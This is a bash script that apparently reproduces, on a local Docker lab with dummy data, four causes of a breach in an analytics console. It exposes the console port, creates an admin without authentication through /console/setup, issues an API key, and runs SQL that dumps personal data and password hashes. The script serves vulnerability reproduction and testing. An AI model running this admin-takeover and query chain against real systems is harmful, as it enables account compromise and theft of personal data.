#!/usr/bin/env bash
# main ブランチ（脆弱な構成）で、公表された4つの構造上の要因をローカルだけで再現する。
# 1つでも期待どおりに再現できなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-22260}"
ANALYTICS_PORT="${LAB_ANALYTICS_PORT:-22261}"
BASE_URL="http://127.0.0.1:${PORT}"
ANALYTICS_URL="http://127.0.0.1:${ANALYTICS_PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-analytics-isolation-portal" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "jusnity-analytics-isolation-portal did not become ready on ${BASE_URL}"

echo "=== [1] Cause 2: analytics console is reachable from the host without any source restriction ==="
health="$(curl -fsS -m 5 "${ANALYTICS_URL}/console/health" || true)"
printf '%s' "$health" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="lab-analytics-console" and d.get("version")=="1.4.2" else 1)' 2>/dev/null \
  || fail "expected lab-analytics-console 1.4.2 on ${ANALYTICS_URL}, got: ${health:0:200}"
api_cid="$(docker compose ps -q analytics)"
[[ -n "$api_cid" ]] || fail "analytics container not found in this compose project"
bindings="$(docker inspect -f '{{json .NetworkSettings.Ports}}' "$api_cid")"
python3 - "$bindings" "$ANALYTICS_PORT" <<'PY'
import json, sys
ports = json.loads(sys.argv[1]) or {}
b = ports.get("8100/tcp") or []
if not any(x.get("HostPort") == sys.argv[2] for x in b):
    sys.exit(f"FAIL: analytics 8100/tcp is not published directly to the host: {ports}")
PY
echo "REPRODUCED cause 2: analytics container publishes 8100/tcp directly on host port ${ANALYTICS_PORT}."

echo "=== [2] Cause 1: unpatched 1.4.2 lets an unauthenticated client create an admin via /console/setup ==="
intruder="lab_intruder_$RANDOM$RANDOM"
intruder_pw="pw_$RANDOM$RANDOM"
code="$(curl -sS -o "$TMP_DIR/setup.json" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' \
  -d "{\"username\":\"${intruder}\",\"password\":\"${intruder_pw}\"}" "${ANALYTICS_URL}/console/setup")"
[[ "$code" == "201" ]] || fail "expected unauthenticated setup to return 201 on vulnerable main, got ${code}"
code="$(curl -sS -o "$TMP_DIR/login.json" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' \
  -d "{\"username\":\"${intruder}\",\"password\":\"${intruder_pw}\"}" "${ANALYTICS_URL}/console/login")"
[[ "$code" == "200" ]] || fail "expected login as the created admin to succeed, got ${code}"
token="$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1])); print(d["token"] if d.get("role")=="admin" else "")' "$TMP_DIR/login.json")"
[[ -n "$token" ]] || fail "login did not return an admin session"
code="$(curl -sS -o "$TMP_DIR/key.json" -w '%{http_code}' -m 5 -X POST -H "Authorization: Bearer ${token}" "${ANALYTICS_URL}/console/api-keys")"
[[ "$code" == "201" ]] || fail "expected API key creation to succeed, got ${code}"
api_key="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1])).get("api_key",""))' "$TMP_DIR/key.json")"
[[ "$api_key" == lak_* ]] || fail "unexpected API key format"
echo "REPRODUCED cause 1: created admin '${intruder}' without authentication and issued an API key."

run_query() {
  # $1 = 出力ファイル, $2 = SQL
  python3 - "$2" > "$TMP_DIR/q_body.json" <<'PY'
import json, sys
print(json.dumps({"sql": sys.argv[1]}))
PY
  curl -sS -o "$1" -w '%{http_code}' -m 10 -H 'Content-Type: application/json' -H "Authorization: Bearer ${api_key}" \
    --data-binary "@$TMP_DIR/q_body.json" "${ANALYTICS_URL}/console/api/query"
}

echo "=== [3] Cause 4a: the analytics DB role can read personal data in the production schema ==="
code="$(run_query "$TMP_DIR/whoami.json" "SELECT current_user AS u")"
[[ "$code" == "200" ]] || fail "expected SELECT current_user to succeed, got ${code}"
code="$(run_query "$TMP_DIR/pii.json" "SELECT a.full_name, a.phone, a.email, c.individual_number, c.bank_account FROM lab_core.applicants a JOIN lab_core.contract_records c ON c.applicant_id = a.applicant_id ORDER BY a.applicant_id")"
[[ "$code" == "200" ]] || fail "expected the PII query to succeed on vulnerable main, got ${code}"
code="$(run_query "$TMP_DIR/users.json" "SELECT email, password_hash FROM lab_core.tenant_users ORDER BY user_id")"
[[ "$code" == "200" ]] || fail "expected the tenant user query to succeed on vulnerable main, got ${code}"
python3 - "$TMP_DIR/whoami.json" "$TMP_DIR/pii.json" "$TMP_DIR/users.json" <<'PY'
import json, sys
who, pii, users = (json.load(open(p, encoding="utf-8")) for p in sys.argv[1:4])
if who.get("rows") != [["lab_analytics"]]:
    sys.exit(f"FAIL: expected analytics to connect as lab_analytics, got {who}")
flat = json.dumps(pii, ensure_ascii=False)
for marker in ("山田 太郎", "090-0000-0011", "DEMO-MN-0001", "サンプル銀行 普通 0000001"):
    if marker not in flat:
        sys.exit(f"FAIL: expected PII marker {marker!r} in analytics query result")
if "yumi.kobayashi@example.invalid" not in json.dumps(users, ensure_ascii=False):
    sys.exit("FAIL: expected tenant user email in analytics query result")
print(f"REPRODUCED cause 4a: lab_analytics read {len(pii['rows'])} applicant+contract rows with names, phones and individual numbers.")
PY

echo "=== [4] Cause 4b: data of a tenant whose contract ended on 2024-06-30 is never deleted ==="
docker compose exec -T portal python /app/nightly.py > "$TMP_DIR/nightly.json" || fail "nightly job command failed"
code="$(run_query "$TMP_DIR/expired.json" "SELECT t.tenant_code, t.contract_end_date::text, count(a.applicant_id)::int FROM lab_core.tenants t LEFT JOIN lab_core.applicants a ON a.tenant_id = t.tenant_id WHERE t.tenant_code = 'T-CHARLIE' GROUP BY 1, 2")"
[[ "$code" == "200" ]] || fail "expected the expired tenant query to succeed, got ${code}"
code="$(run_query "$TMP_DIR/expired_pii.json" "SELECT a.full_name, c.individual_number FROM lab_core.applicants a JOIN lab_core.contract_records c ON c.applicant_id = a.applicant_id WHERE a.tenant_id = 3")"
[[ "$code" == "200" ]] || fail "expected the expired tenant PII query to succeed, got ${code}"
python3 - "$TMP_DIR/nightly.json" "$TMP_DIR/expired.json" "$TMP_DIR/expired_pii.json" <<'PY'
import json, sys
nightly = json.loads(open(sys.argv[1], encoding="utf-8").read().strip().splitlines()[-1])
expired = json.load(open(sys.argv[2], encoding="utf-8"))
pii = json.dumps(json.load(open(sys.argv[3], encoding="utf-8")), ensure_ascii=False)
if nightly.get("purged_tenants") != 0:
    sys.exit(f"FAIL: expected the nightly job to purge nothing on vulnerable main, got {nightly}")
if expired.get("rows") != [["T-CHARLIE", "2024-06-30", 2]]:
    sys.exit(f"FAIL: expected T-CHARLIE (ended 2024-06-30) to still hold 2 applicants, got {expired}")
if "伊藤 健太" not in pii or "DEMO-MN-0005" not in pii:
    sys.exit("FAIL: expected the expired tenant's applicant and individual number to remain")
print("REPRODUCED cause 4b: after the nightly job, T-CHARLIE (contract ended 2024-06-30) still holds 2 applicants incl. an individual number.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
